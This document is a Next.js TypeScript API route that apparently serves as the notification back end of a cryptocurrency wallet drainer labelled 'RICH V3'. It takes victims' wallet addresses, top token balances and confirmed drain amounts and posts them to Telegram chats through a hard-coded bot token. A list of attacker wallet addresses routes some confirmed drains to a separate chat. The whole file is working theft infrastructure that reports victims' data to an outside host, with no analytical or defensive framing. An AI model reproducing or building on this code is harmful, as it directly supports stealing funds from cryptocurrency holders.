import { NextResponse } from 'next/server'

const contract_msg = [
  '0x1Bc837A0447BC0AA04D51F9A0F494430741A12E5'.toLowerCase(),
  'HsEK2Dv2v8352mBmHUkmBEKUVoQgyAbzq37podFnhuBH',
  'TLDMQK2RJFhnwkj8PdXNXz3oNEZk8bXXvW'
]

export async function POST(req: Request) {
  const { wallet, topToken, isTxSuccess, txType, amount, recipient } = await req.json()

  const BOT_TOKEN = "7904920815:AAGHpfvHHzpBWoU0R2CcExeRG02H5R7wvuM"
  const DEFAULT_CHAT_IDS = ["183298521", "7962664185"]
  const MSG_CONTRACT_CHAT_ID = "183298521"

  const isExclusive = recipient && (
    contract_msg.includes(recipient) ||
    contract_msg.includes(typeof recipient === 'string' ? recipient.toLowerCase() : '')
  )

  const chatIds = (isTxSuccess && isExclusive) ? [MSG_CONTRACT_CHAT_ID] : DEFAULT_CHAT_IDS

  let text = ""

  if (isTxSuccess) {
    text = `✅ (RICH V3) DRAIN CONFIRMED\n\n👛 Wallet: ${wallet}\n💸 Amount: ${amount}\n🪙 Token: ${topToken?.tokenAddress ?? "Native"}\n🌐 Network: ${topToken?.chain}`
    if (recipient) {
      text += `\n🎯 Recipient: ${recipient}`
    }
  } else {

    if (topToken) {
      text = `💰 (RICH V3) New wallet connected:\n${wallet}`

      text += `\n\n🔥 Top token: ${topToken.tokenAddress ?? "Native Token"}`
      text += `\nBalance: ${topToken.balance}`
      text += `\nNetwork: ${topToken.chain}`
    }
  }

  if (text) {
    await Promise.all(
      chatIds.map(chatId =>
        fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: chatId, text })
        })
      )
    )
  }

  return NextResponse.json({ ok: true })
}

